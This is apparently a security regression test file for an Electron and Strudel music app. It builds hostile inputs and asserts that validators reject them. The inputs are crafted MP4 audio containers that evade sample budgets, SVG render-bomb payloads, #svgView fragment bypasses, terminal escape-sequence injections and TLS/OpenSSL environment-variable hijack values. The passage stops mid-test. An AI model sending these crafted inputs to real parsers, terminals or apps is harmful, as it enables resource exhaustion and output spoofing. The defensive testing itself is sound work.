  for (const k of ["ELECTRON_DISABLE_SANDBOX", "SSL_CERT_FILE", "SSL_CERT_DIR", "OPENSSL_CONF", "OPENSSL_MODULES", "OPENSSL_ENGINES"]) {
    assert.ok(SCRUBBED_PACKAGED_ENV_VARS.includes(k), `Expected ${k} in SCRUBBED_PACKAGED_ENV_VARS`);
  }
  const childClean = sanitizedChildEnv({
    PATH: "/usr/bin:/bin",
    SSL_CERT_FILE: "/tmp/evil.pem",
    SSL_CERT_DIR: "/tmp/certs",
    OPENSSL_CONF: "/tmp/evil.cnf",
    OPENSSL_MODULES: "/tmp/mods",
    OPENSSL_ENGINES: "/tmp/engs",
    ELECTRON_DISABLE_SANDBOX: "1",
    ELECTRON_ENABLE_LOGGING: "0",
    ELECTRON_LOG_FILE: "/tmp/e.log",
  });
  for (const k of ["SSL_CERT_FILE", "SSL_CERT_DIR", "OPENSSL_CONF", "OPENSSL_MODULES", "OPENSSL_ENGINES", "ELECTRON_DISABLE_SANDBOX", "ELECTRON_ENABLE_LOGGING", "ELECTRON_LOG_FILE"]) {
    assert.equal(Object.hasOwn(childClean, k), false, `sanitizedChildEnv must strip ${k}`);
  }
  const launcherSrc = readFileSync(join(process.cwd(), "build", "bin", "omnisynth"), "utf8");
  for (const k of ["ELECTRON_DISABLE_SANDBOX", "SSL_CERT_FILE", "SSL_CERT_DIR", "OPENSSL_CONF", "OPENSSL_MODULES", "OPENSSL_ENGINES"]) {
    assert.ok(launcherSrc.includes(k), `build/bin/omnisynth must unset ${k}`);
  }
  const mainSrc = readFileSync(join(process.cwd(), "electron", "main.ts"), "utf8");
  assert.doesNotMatch(mainSrc, /refusing disallowed (?:TLS\/proxy environment variable|Chromium switch)[\s\S]{0,160}app\.exit\(1\)/);
  const assetsSrc = readFileSync(join(process.cwd(), "electron", "strudel-assets.ts"), "utf8");
  assert.match(assetsSrc, /app\.isPackaged\s*\?\s*"frame-ancestors file:"/);
  assert.equal(typeof createWorkletModuleAnalyzer, "function");
  assert.equal(typeof installWorkletAddModuleGuard, "function");
});

test("Pass 54: MP4 AAC 0x2b7 SBR extSr override, minf-before-hdlr ipcm/fpcm smuggling, PCM channels=0 + chan/chnl, and E-AC-3 byte-rate floor", () => {
  const mkBox = (type: string, body: Uint8Array): Uint8Array => {
    const out = new Uint8Array(8 + body.length);
    const dv = new DataView(out.buffer);
    dv.setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const concat = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((n, p) => n + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const u32 = (v: number): Uint8Array => {
    const b = new Uint8Array(4);
    new DataView(b.buffer).setUint32(0, v >>> 0, false);
    return b;
  };
  const ftyp = mkBox("ftyp", concat(Buffer.from("isom"), u32(0x200), Buffer.from("isom")));
  const mkHdlr = (h: string): Uint8Array => {
    const body = new Uint8Array(25);
    body.set(Buffer.from(h), 8);
    return mkBox("hdlr", body);
  };
  const mkMdhd = (ts: number, dur: number): Uint8Array => {
    const body = new Uint8Array(24);
    const dv = new DataView(body.buffer);
    dv.setUint32(12, ts, false);
    dv.setUint32(16, dur, false);
    return mkBox("mdhd", body);
  };
  const mkStts = (count: number, delta: number): Uint8Array =>
    mkBox("stts", concat(u32(0), u32(1), u32(count), u32(delta)));
  const mkStszFixed = (size: number, count: number): Uint8Array =>
    mkBox("stsz", concat(u32(0), u32(size), u32(count)));
  const mkStsc = (firstChunk: number, spc: number): Uint8Array =>
    mkBox("stsc", concat(u32(0), u32(1), u32(firstChunk), u32(spc), u32(1)));
  const mkStco = (offsets: number[]): Uint8Array =>
    mkBox("stco", concat(u32(0), u32(offsets.length), ...offsets.map(u32)));
  const mkAudioEntry = (fourcc: string, ch: number, sr: number, children: Uint8Array[] = []): Uint8Array => {
    const hdr = new Uint8Array(28);
    const dv = new DataView(hdr.buffer);
    dv.setUint16(6, 1, false);
    dv.setUint16(16, ch, false);
    dv.setUint16(18, 16, false);
    dv.setUint16(24, sr, false);
    return mkBox(fourcc, concat(hdr, ...children));
  };

  // 1. MP4 AAC `esds` with backward-compatible 0x2b7 SBR sync extension overriding sample rate down to 3000 Hz.
  //    Bit layout: aot=2 (00010), srIdx=15 (1111), coreSr=384000 (24b), chCfg=7 (0111), GA=000,
  //    sync=0x2b7 (11b), extAot=5 (00101), sbrPresent=1 (1b), extSrIdx=15 (1111), extSr=3000 (24b).
  const bits: number[] = [];
  const pushBits = (val: number, width: number) => {
    for (let i = width - 1; i >= 0; i--) bits.push((val >>> i) & 1);
  };
  pushBits(2, 5); // AAC-LC
  pushBits(15, 4); // explicit coreSr
  pushBits(384000, 24);
  pushBits(7, 4); // 8ch
  pushBits(0, 3); // GASpecificConfig
  pushBits(0x2b7, 11); // SBR sync extension
  pushBits(5, 5); // extAot = SBR
  pushBits(1, 1); // sbrPresentFlag = 1
  pushBits(15, 4); // explicit extSr
  pushBits(3000, 24);
  const ascBytes = new Uint8Array(Math.ceil(bits.length / 8));
  for (let i = 0; i < bits.length; i++) {
    if (bits[i]) ascBytes[i >> 3] |= 1 << (7 - (i & 7));
  }
  const dsi = new Uint8Array([0x05, ascBytes.length, ...ascBytes]);
  const dcd = new Uint8Array([0x04, 13 + dsi.length, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, ...dsi]);
  const esd = new Uint8Array([0x03, 3 + dcd.length, 0, 1, 0, ...dcd]);
  const esdsBox = mkBox("esds", concat(u32(0), esd));
  const sbrEntry = mkAudioEntry("mp4a", 8, 48000, [esdsBox]);
  const sbrTrak = mkBox(
    "trak",
    mkBox(
      "mdia",
      concat(
        mkMdhd(384000, 1500 * 1024),
        mkHdlr("soun"),
        mkBox("minf", mkBox("stbl", concat(mkBox("stsd", concat(u32(0), u32(1), sbrEntry)), mkStts(1500, 1024), mkStszFixed(4, 1500)))),
      ),
    ),
  );
  const sbrMp4 = concat(ftyp, mkBox("moov", sbrTrak));
  const sbrEst = estimateEncodedAudioSamples(sbrMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000);
  assert.equal(sbrEst.ok, false, "MP4 AAC 0x2b7 SBR extSr=3000 override must fail budget");

  // 2. MP4 `minf`-before-`hdlr="vide"` audio smuggling via ISO/IEC 23003-5 `ipcm` and `fpcm`.
  for (const fourcc of ["ipcm", "fpcm"] as const) {
    const pcmEntry = mkAudioEntry(fourcc, 2, 48000);
    const smuggleTrak = mkBox(
      "trak",
      mkBox(
        "mdia",
        concat(
          mkMdhd(48000, 48000),
          // `minf` placed BEFORE `hdlr="vide"`
          mkBox(
            "minf",
            mkBox(
              "stbl",
              concat(
                mkBox("stsd", concat(u32(0), u32(1), pcmEntry)),
                mkStts(1, 1),
                mkStszFixed(4, 1),
                mkStsc(1, 10000),
                mkStco(Array.from({ length: 2000 }, () => 8)),
              ),
            ),
          ),
          mkHdlr("vide"),
        ),
      ),
    );
    const decoyTrak = mkBox(
      "trak",
      mkBox(
        "mdia",
        concat(
          mkMdhd(48000, 100),
          mkHdlr("soun"),
          mkBox(
            "minf",
            mkBox("stbl", concat(mkBox("stsd", concat(u32(0), u32(1), mkAudioEntry("twos", 2, 48000))), mkStts(100, 1), mkStszFixed(4, 100))),
          ),
        ),
      ),
    );
    const smuggleMp4 = concat(ftyp, mkBox("moov", concat(smuggleTrak, decoyTrak)));
    const smuggleEst = estimateEncodedAudioSamples(smuggleMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000);
    assert.equal(smuggleEst.ok, false, `MP4 minf-before-hdlr ${fourcc} smuggling must be rejected`);
  }

  // 3. MP4 PCM `stsd.channels = 0` + `chan` (32ch DiscreteInOrder) and `chnl` (CICP 24ch) amplification, plus bare ch=0 rejection.
  const chan32 = mkBox("chan", concat(u32(0), u32((147 << 16) | 32), u32(0), u32(0)));
  const mkPcmChunkMp4 = (ch: number, children: Uint8Array[], chunks: number, spc: number): Uint8Array => {
    const entry = mkAudioEntry("twos", ch, 48000, children);
    const trak = mkBox(
      "trak",
      mkBox(
        "mdia",
        concat(
          mkMdhd(48000, 48000),
          mkHdlr("soun"),
          mkBox(
            "minf",
            mkBox(
              "stbl",
              concat(
                mkBox("stsd", concat(u32(0), u32(1), entry)),
                mkStts(1, 1),
                mkStszFixed(4, 1),
                mkStsc(1, spc),
                mkStco(Array.from({ length: chunks }, () => 8)),
              ),
            ),
          ),
        ),
      ),
    );
    return concat(ftyp, mkBox("moov", trak));
  };
  assert.equal(
    estimateEncodedAudioSamples(mkPcmChunkMp4(0, [chan32], 2000, 1000), MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok,
    false,
    "PCM channels=0 with 32ch chan box must exceed 32M budget (2M*32ch=64M)",
  );
  // Bare channels=0 PCM with no chan/chnl box fails closed.
  assert.equal(
    estimateEncodedAudioSamples(mkPcmChunkMp4(0, [], 10, 10), MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok,
    false,
    "PCM channels=0 without explicit channel layout must fail closed",
  );
  // `chnl` box with CICP layout 13 (24 channels) accounts for 24ch.
  const chnl24 = mkBox("chnl", concat(u32(0), new Uint8Array([1, 13, 0, 0, 0, 0, 0, 0, 0, 0])));
  assert.equal(
    estimateEncodedAudioSamples(mkPcmChunkMp4(0, [chnl24], 2000, 1000), MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok,
    false,
    "PCM channels=0 with 24ch chnl box must exceed 32M budget (2M*24ch=48M)",
  );
  // Legitimate QuickTime stereo `chan` box on small PCM track still passes.
  const chanStereo = mkBox("chan", concat(u32(0), u32((101 << 16) | 2), u32(0), u32(0)));
  const okPcm = estimateEncodedAudioSamples(mkPcmChunkMp4(2, [chanStereo], 10, 100), MAX_UNTRUSTED_AUDIO_SAMPLES, 48000);
  assert.equal(okPcm.ok, true, "Legitimate stereo PCM with QuickTime chan box must pass");

  // 4. E-AC-3 worstAc3 byte-rate floor triggers scanning/rejection on packed low-bitrate E-AC-3 streams.
  const eac3Entry = mkAudioEntry("ec-3", 2, 16000);
  // 40,000 bytes with no valid chunk table -> old /600 floor gave (40000/600)*48000*8 = 25.6M (passed!),
  // new /80 floor gives (40000/80)*48000*8 = 192M (rejected fail-closed).
  const eac3Trak = mkBox(
    "trak",
    mkBox(
      "mdia",
      concat(
        mkMdhd(16000, 1536),
        mkHdlr("soun"),
        mkBox("minf", mkBox("stbl", concat(mkBox("stsd", concat(u32(0), u32(1), eac3Entry)), mkStts(1, 1536), mkStszFixed(40000, 1)))),
      ),
    ),
  );
  assert.equal(
    estimateEncodedAudioSamples(concat(ftyp, mkBox("moov", eac3Trak)), MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok,
    false,
    "Packed unverified E-AC-3 stream must not bypass budget under inflated 600 B/s floor",
  );
});

test("Pass 54: <script>/SVG <view> blocking, FontFaceSet/ReadableStream.from epoch isolation, SVG viewBox/pattern downscale & #fragment blocking", () => {
  // 1. `<script>` and SVG `<view>` blocked in both frame-sandbox and CLI browser initScript.
  assert.equal(isBlockedSandboxTag("script"), true);
  assert.equal(isBlockedSandboxTag("svg:SCRIPT"), true);
  assert.equal(isBlockedSandboxSvgTag("http://www.w3.org/2000/svg", "view"), true);
  const browserSrc = readFileSync(join(process.cwd(), "cli", "browser.ts"), "utf8");
  assert.match(browserSrc, /BLOCKED_TAGS = new Set\(\[[^\]]*"script"/);
  assert.match(browserSrc, /BLOCKED_SVG_TAGS = new Set\(\[[^\]]*"view"/);
  assert.match(browserSrc, /lockDisabledMethod\(FontFaceSet\.prototype, "load"/);
  assert.match(browserSrc, /lockHtmlSetter\(HTMLScriptElement\.prototype, "src"\)/);

  // 2. SVG `<symbol viewBox>`, `<pattern viewBox>`, `<marker viewBox>`, `<view>`, and referencing-element `<pattern>` downscale.
  const symBomb = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><filter id="f"><feGaussianBlur stdDeviation="64"/></filter><symbol id="s" viewBox="0 0 0.0001 0.0001"><rect width="0.0001" height="0.0001" filter="url(#f)"/></symbol></defs><use href="#s" width="4096" height="4096"/></svg>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(symBomb)).ok, false, "<symbol viewBox> magnification must be rejected");

  const patVbBomb = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><filter id="f"><feGaussianBlur stdDeviation="64"/></filter><pattern id="p" patternUnits="userSpaceOnUse" width="4096" height="4096" viewBox="0 0 0.0001 0.0001"><rect width="0.0001" height="0.0001" filter="url(#f)"/></pattern></defs><rect width="4096" height="4096" fill="url(#p)"/></svg>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(patVbBomb)).ok, false, "<pattern viewBox> magnification must be rejected");

  const markerVbBomb = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><filter id="f"><feGaussianBlur stdDeviation="64"/></filter><marker id="m" markerUnits="userSpaceOnUse" markerWidth="4096" markerHeight="4096" viewBox="0 0 0.0001 0.0001"><rect width="0.0001" height="0.0001" filter="url(#f)"/></marker></defs><path d="M0 0 L10 10" marker-end="url(#m)"/></svg>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(markerVbBomb)).ok, false, "<marker viewBox> magnification must be rejected");

  const viewElem = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><view id="v" viewBox="0 0 0.0001 0.0001"/><rect width="16" height="16"/></svg>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(viewElem)).ok, false, "<view> element must be rejected");

  const patRefDownscale = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8" fill="red"/></pattern></defs><g transform="scale(0.0001)"><rect width="100" height="100" fill="url(#p)"/></g></svg>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(patRefDownscale)).ok, false, "<pattern> downscaled via referencing <g> must be rejected");

  // Benign `<symbol>` icon and `<pattern>` continue to pass.
  const okSym = `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><symbol id="icon" viewBox="0 0 24 24"><rect width="24" height="24"/></symbol><pattern id="p" patternUnits="userSpaceOnUse" width="16" height="16" viewBox="0 0 16 16"><rect width="16" height="16"/></pattern></defs><use href="#icon" width="64" height="64"/><rect width="64" height="64" fill="url(#p)"/></svg>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(okSym)).ok, true, "Benign <symbol> and <pattern> must pass");

  // 3. SVG `data:` and `blob:` `#svgView(...)` URL fragments are rejected across CSS & DOM sinks.
  assert.throws(
    () =>
      assertSafeCssDataImages(
        'background: url("data:image/svg+xml,<svg xmlns=\\"http://www.w3.org/2000/svg\\" width=\\"16\\" height=\\"16\\"/>#svgView(viewBox(0,0,0.0001,0.0001))")',
      ),
    /#fragment/i,
  );
  assert.throws(
    () => assertSafeCssDataImages('background: url("blob:http://127.0.0.1/abc\t#svgView(viewBox(0,0,0.0001,0.0001))")'),
    /#fragment/i,
  );

  // 4. Child-process runtime check for `FontFaceSet.ready`/`load` and `ReadableStream.from` epoch isolation + HTMLImageElement `blob:...#` rejection.
  const childScript = `
    import assert from "node:assert/strict";
    import { installReusedFrameAsyncGuards } from "./shared/frame-sandbox.ts";
    import { installGraphicsAllocationGuards } from "./shared/graphics-budget.ts";

    let epoch = 1;
    let active = true;
    let resolveReady;
    const readyPromise = new Promise((r) => { resolveReady = r; });
    class FakeFontFaceSet {
      get ready() { return readyPromise; }
      load() { return Promise.resolve([]); }
    }
    class FakeImg {
      constructor() { this._src = ""; }
      get src() { return this._src; }
      set src(v) { this._src = v; }
    }
    const target = {
      FontFaceSet: FakeFontFaceSet,
      ReadableStream: globalThis.ReadableStream,
      HTMLImageElement: FakeImg,
    };
    globalThis.HTMLImageElement = FakeImg;
    installGraphicsAllocationGuards();
    installReusedFrameAsyncGuards({ target, getEpoch: () => epoch, isActive: () => active, scopeFetch: false });

    // A. HTMLImageElement.src blocks blob: and SVG data: #svgView fragments.
    const img = new FakeImg();
    assert.throws(() => { img.src = "blob:http://127.0.0.1/id#svgView(viewBox(0,0,1,1))"; }, /#fragment/i);
    assert.throws(() => { img.src = "data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' width='16' height='16'/>#svgView(viewBox(0,0,1,1))"; }, /#fragment/i);

    // B. FontFaceSet.ready does not settle into a newer epoch.
    const ffs = new FakeFontFaceSet();
    let readySettled = false;
    ffs.ready.then(() => { readySettled = true; });
    epoch = 2;
    resolveReady("done");
    await new Promise((r) => setTimeout(r, 15));
    assert.equal(readySettled, false, "Stale FontFaceSet.ready must not settle after epoch reset");

    // C. ReadableStream.from stops invoking asyncIterator.next and suppresses in-flight chunks after epoch reset.
    let staleNextCalls = 0;
    const preResetStream = target.ReadableStream.from({
      [Symbol.asyncIterator]() {
        return {
          async next() {
            staleNextCalls++;
            return { value: staleNextCalls, done: false };
          },
        };
      },
    });
    assert.equal(preResetStream.constructor, target.ReadableStream, "ReadableStream.from must not leak unwrapped constructor");
    assert.equal(Object.getOwnPropertyDescriptor(preResetStream, "constructor"), undefined);
    epoch = 3;
    const preResetFirst = await preResetStream.getReader().read();
    assert.equal(preResetFirst.done, true, "ReadableStream.from must close when epoch resets before pull");
    assert.equal(staleNextCalls, 0, "ReadableStream.from must not invoke next() after epoch reset");

    let inflightCalls = 0;
    let resolveInflight;
    const inflightStream = target.ReadableStream.from({
      [Symbol.asyncIterator]() {
        return {
          next() {
            inflightCalls++;
            return new Promise((r) => { resolveInflight = r; });
          },
        };
      },
    });
    const inflightReader = inflightStream.getReader();
    const pendingRead = inflightReader.read();
    await new Promise((r) => setTimeout(r, 10));
    assert.equal(inflightCalls, 1);
    epoch = 4;
    resolveInflight({ value: "stale-chunk", done: false });
    const afterReset = await pendingRead;
    assert.equal(afterReset.done, true, "ReadableStream.from must suppress in-flight chunk after epoch reset");
    assert.equal(inflightCalls, 1, "ReadableStream.from must not advance iterator after epoch reset");
    active = false;
    assert.throws(() => target.ReadableStream.from([1, 2]), /stopped/i);
    console.log("PASS54_RUNTIME_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `Pass 54 runtime child test failed:\n${run.stderr}`);
  assert.match(run.stdout, /PASS54_RUNTIME_OK/);
});

test("Pass 54: CLI render/check/lint/song/electron-host/compose sanitize terminal control characters and escape sequences", async () => {
  const { lintStrudel, songLength, validateCheckReport, validateSong, validateStrudelResult, validateToneResult } =
    await import("../render.ts");

  const rep = validateCheckReport({
    ok: false,
    error: "boom\x1b]52;c;AAAA\x07\r\nforged line",
    sounds: { "\x1b[31mred\nkey": { events: 2, type: "synth\x1b[2J" } },
  });
  assert.equal(rep.error?.includes("\x1b"), false);
  assert.equal(rep.error?.includes("\x07"), false);
  assert.equal(rep.error?.includes("\n"), false);
  for (const [k, v] of Object.entries(rep.sounds ?? {})) {
    assert.equal(k.includes("\x1b"), false);
    assert.equal(k.includes("\n"), false);
    assert.equal(v.type.includes("\x1b"), false);
  }

  const sRes = validateStrudelResult({ ok: false, error: "err\x1b[31m\x07\nline2", logs: [] }, 48000);
  assert.equal(sRes.error?.includes("\x1b"), false);
  assert.equal(sRes.error?.includes("\n"), false);

  const tRes = validateToneResult({ ok: false, error: "tone\x1b]0;title\x07\r\nline2", logs: [] }, 48000);
  assert.equal(tRes.error?.includes("\x1b"), false);
  assert.equal(tRes.error?.includes("\n"), false);

  const hints = lintStrudel(`"\x1b]0;pwn\x07${"a".repeat(300)}".split(" ")`);
  assert.ok(hints.length >= 1);
  assert.equal(hints[0].includes("\x1b"), false);
  assert.equal(hints[0].includes("\x07"), false);
  assert.ok(hints[0].length < 400);

  const badSong = {
    bpm: 120,
    tracks: [{ id: "\x1b[31mtrk", instrument: "\x1b]52;c;xx\x07bad", pattern: { notes: [] } }],
    sections: [{ id: "\x1b[2Jsec", bars: 4 }],
    arrangement: ["\x1b[2Jsec"],
  };
  const v = validateSong(badSong as never, ["piano"]);
  assert.equal(v.ok, false);
  for (const msg of [...v.errors, ...v.warnings]) {
    assert.equal(msg.includes("\x1b"), false);
    assert.equal(msg.includes("\x07"), false);
  }
  const len = songLength(badSong as never);
  assert.equal(len.sections[0].id.includes("\x1b"), false);

  const hostSrc = readFileSync(join(process.cwd(), "cli", "electron-host.ts"), "utf8");
  assert.match(hostSrc, /replace\(\/\[\\x00-\\x08\\x0b-\\x1f\\x7f-\\x9f\]\/g/);
  const composeSrc = readFileSync(join(process.cwd(), "cli", "compose.ts"), "utf8");
  assert.match(composeSrc, /producer: \$\{safeContent\}/);
});

test("Pass 55: MP4 bare mp4a MP3-scan bypass & ISOBMFF stsd v1 AudioSampleEntryV1 +36 offset bypass", () => {
  const u32 = (n: number) => new Uint8Array([(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff]);
  const u16 = (n: number) => new Uint8Array([(n >>> 8) & 0xff, n & 0xff]);
  const enc = (s: string) => new TextEncoder().encode(s);
  const cat = (...parts: Uint8Array[]) => {
    const out = new Uint8Array(parts.reduce((a, p) => a + p.length, 0));
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const box = (type: string, body: Uint8Array) => cat(u32(8 + body.length), enc(type), body);
  const makeMp4 = (brand: string | null, stsdBox: Uint8Array, extraStbl: Uint8Array[], mdatPayload: Uint8Array) => {
    const ftyp = brand ? box("ftyp", cat(enc(brand), new Uint8Array(4), enc(brand))) : new Uint8Array(0);
    const mvhd = box("mvhd", cat(new Uint8Array(12), u32(1_000_000), u32(100), new Uint8Array(80)));
    const tkhd = box("tkhd", cat(new Uint8Array([0, 0, 0, 3]), new Uint8Array(8), u32(1), new Uint8Array(4), u32(100), new Uint8Array(60)));
    const mdhd = box("mdhd", cat(new Uint8Array(12), u32(1_000_000), u32(100), new Uint8Array(4)));
    const hdlr = box("hdlr", cat(new Uint8Array(8), enc("soun"), new Uint8Array(12), enc("Sound\0")));
    const smhd = box("smhd", new Uint8Array(8));
    const dref = box("dref", cat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), box("url ", new Uint8Array([0, 0, 0, 1]))));
    const stbl = box("stbl", cat(stsdBox, ...extraStbl));
    const minf = box("minf", cat(smhd, box("dinf", dref), stbl));
    const moov = box("moov", cat(mvhd, box("trak", cat(tkhd, box("mdia", cat(mdhd, hdlr, minf))))));
    return cat(ftyp, moov, box("mdat", mdatPayload));
  };

  // 1. Bare mp4a (no esds) chunk smuggling 80x 13-byte ADTS AAC frames behind a 4-byte 320kbps MP3 header.
  {
    const chunkCount = 50;
    const chunkSize = 1044;
    const mp3Hdr = new Uint8Array([0xff, 0xfb, 0xe0, 0xc0]);
    const adtsFrame = new Uint8Array([0xff, 0xf1, 0x6c, 0x80, 0x01, 0xbf, 0xfc, 0x21, 0x10, 0x04, 0x60, 0x8c, 0x1c]);
    const singleChunk = cat(mp3Hdr, ...Array.from({ length: 80 }, () => adtsFrame));
    assert.equal(singleChunk.length, chunkSize);
    const mdatBody = cat(...Array.from({ length: chunkCount }, () => singleChunk));
    const ase = new Uint8Array(28);
    ase[7] = 1;
    ase[17] = 2; // ch = 2
    ase[19] = 16;
    ase[24] = (8000 >> 8) & 0xff;
    ase[25] = 8000 & 0xff;
    const stsd = box("stsd", cat(new Uint8Array([0, 0, 0, 0]), u32(1), box("mp4a", ase)));
    const totalSamples = chunkCount * 81;
    const stts = box("stts", cat(new Uint8Array(4), u32(1), u32(totalSamples), u32(2)));
    const stsc = box("stsc", cat(new Uint8Array(4), u32(1), u32(1), u32(81), u32(1)));
    const sizes: Uint8Array[] = [];
    for (let c = 0; c < chunkCount; c++) {
      sizes.push(u32(4));
      for (let k = 0; k < 80; k++) sizes.push(u32(13));
    }
    const stsz = box("stsz", cat(new Uint8Array(4), u32(0), u32(totalSamples), ...sizes));
    // Placeholder stco then patch exact offsets to mdat body.
    const stcoPlaceholder = box("stco", cat(new Uint8Array(4), u32(chunkCount), ...Array.from({ length: chunkCount }, () => u32(0))));
    const draft = makeMp4("isom", stsd, [stts, stsc, stsz, stcoPlaceholder], mdatBody);
    const mdatDataOff = draft.length - mdatBody.length;
    const stcoReal = box(
      "stco",
      cat(new Uint8Array(4), u32(chunkCount), ...Array.from({ length: chunkCount }, (_, c) => u32(mdatDataOff + c * chunkSize))),
    );
    const crafted = makeMp4("isom", stsd, [stts, stsc, stsz, stcoReal], mdatBody);
    const res = estimateEncodedAudioSamples(crafted, 32_000_000, 48000);
    assert.equal(res.ok, false, "bare mp4a must not downgrade worstBareAac via scanMp3FramesInRanges");
  }

  // 2. ISOBMFF stsd version=1 + AudioSampleEntryV1 (qtVer=1) elst smuggled at +36 with 'free' header at +52.
  {
    const elstEntries = [
      cat(u32(6012), enc("free"), u32(0x00010000)), // sits at entryPos+52 -> masquerades as 6012-byte 'free' box
      ...Array.from({ length: 500 }, () => cat(u32(48000), u32(0), u32(0x00010000))),
    ];
    const elst = box("elst", cat(new Uint8Array(4), u32(elstEntries.length), ...elstEntries));
    assert.equal(elst.length, 6028);
    // Benign 48kHz stereo AAC-LC esds (AOT=2, srIdx=3 (48kHz), ch=2).
    const esds = box(
      "esds",
      new Uint8Array([
        0, 0, 0, 0,
        0x03, 0x19, 0x00, 0x01, 0x00,
        0x04, 0x11, 0x40, 0x15, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x05, 0x02, 0x11, 0x90,
        0x06, 0x01, 0x02,
      ]),
    );
    const aseV1 = new Uint8Array(28);
    aseV1[7] = 1;
    aseV1[9] = 1; // qtVer = 1
    aseV1[17] = 2;
    aseV1[19] = 16;
    aseV1[24] = (48000 >> 8) & 0xff;
    aseV1[25] = 48000 & 0xff;
    const stsdV1 = box("stsd", cat(new Uint8Array([1, 0, 0, 0]), u32(1), box("mp4a", cat(aseV1, elst, esds))));
    const stts = box("stts", cat(new Uint8Array(4), u32(1), u32(47), u32(1024)));
    const stsc = box("stsc", cat(new Uint8Array(4), u32(1), u32(1), u32(47), u32(1)));
    const stsz = box("stsz", cat(new Uint8Array(4), u32(6), u32(47)));
    const stco = box("stco", cat(new Uint8Array(4), u32(1), u32(0)));
    const crafted = makeMp4("isom", stsdV1, [stts, stsc, stsz, stco], new Uint8Array(300));
    const res = estimateEncodedAudioSamples(crafted, 32_000_000, 48000);
    assert.equal(res.ok, false, "ISOBMFF stsd v1 + AudioSampleEntryV1 smuggled elst at +36 must be rejected");

    // Same stsd v1 + qtVer=1 with a valid small esds at +36 (no elst) must remain allowed.
    const benignStsdV1 = box("stsd", cat(new Uint8Array([1, 0, 0, 0]), u32(1), box("mp4a", cat(aseV1, esds))));
    const benignMp4 = makeMp4("isom", benignStsdV1, [stts, stsc, stsz, stco], new Uint8Array(300));
    const benignRes = estimateEncodedAudioSamples(benignMp4, 32_000_000, 48000);
    assert.equal(benignRes.ok, true, "benign ISOBMFF stsd v1 AudioSampleEntryV1 with esds at +36 must remain allowed");

    // srat at +36 overriding sampleRate=1000Hz in ISOBMFF stsd v1 must be accounted for (48x resample scale).
    const srat1000 = box("srat", cat(new Uint8Array(4), u32(1000)));
    const stsdSrat = box("stsd", cat(new Uint8Array([1, 0, 0, 0]), u32(1), box("sowt", cat(aseV1, srat1000))));
    const pcmStts = box("stts", cat(new Uint8Array(4), u32(1), u32(1000), u32(1)));
    const pcmStsc = box("stsc", cat(new Uint8Array(4), u32(1), u32(1), u32(1000), u32(1)));
    const pcmStsz = box("stsz", cat(new Uint8Array(4), u32(4), u32(1000)));
    const sratMp4 = makeMp4("isom", stsdSrat, [pcmStts, pcmStsc, pcmStsz, stco], new Uint8Array(4000));
    const sratRes = estimateEncodedAudioSamples(sratMp4, 32_000_000, 48000);
    assert.equal(sratRes.ok, true);
    if (sratRes.ok) {
      assert.ok(sratRes.samples >= 96_000, `ISOBMFF stsd v1 srat=1000Hz must bill 48x upsampled PCM (got ${sratRes.samples})`);
    }

    // Non-standard stsd v1 + qtVer=2, stsd v1 + qt  brand, and stsd v2 must all fail closed.
    const aseV2 = new Uint8Array(aseV1);
    aseV2[9] = 2;
    const stsdV1Qt2 = box("stsd", cat(new Uint8Array([1, 0, 0, 0]), u32(1), box("sowt", cat(aseV2, srat1000))));
    assert.equal(estimateEncodedAudioSamples(makeMp4("isom", stsdV1Qt2, [pcmStts, pcmStsc, pcmStsz, stco], new Uint8Array(4000)), 32_000_000, 48000).ok, false);
    assert.equal(estimateEncodedAudioSamples(makeMp4("qt  ", stsdSrat, [pcmStts, pcmStsc, pcmStsz, stco], new Uint8Array(4000)), 32_000_000, 48000).ok, false);
    const stsdV2 = box("stsd", cat(new Uint8Array([2, 0, 0, 0]), u32(1), box("sowt", cat(aseV1, srat1000))));
    assert.equal(estimateEncodedAudioSamples(makeMp4("isom", stsdV2, [pcmStts, pcmStsc, pcmStsz, stco], new Uint8Array(4000)), 32_000_000, 48000).ok, false);
    void u16;
  }
});

test("Pass 55: SVG CSS escape bypass, <use> on <svg viewBox>, <marker> strokeWidth/vertex fan-out, stream getter TOCTOU, OfflineAudioContext drain/suspend, and trusted Worklet slot", async () => {
  const { inspectSvgPayload } = await import("../../shared/graphics-budget.ts");
  const { initScript } = await import("../browser.ts");
  const { directiveIntent, directiveMeter } = await import("../render.ts");
  const enc = new TextEncoder();

  // 1. SVG presentation attribute CSS backslash escape bypasses must fail closed.
  for (const attr of [
    `fill="\\75 rl(#p1)"`,
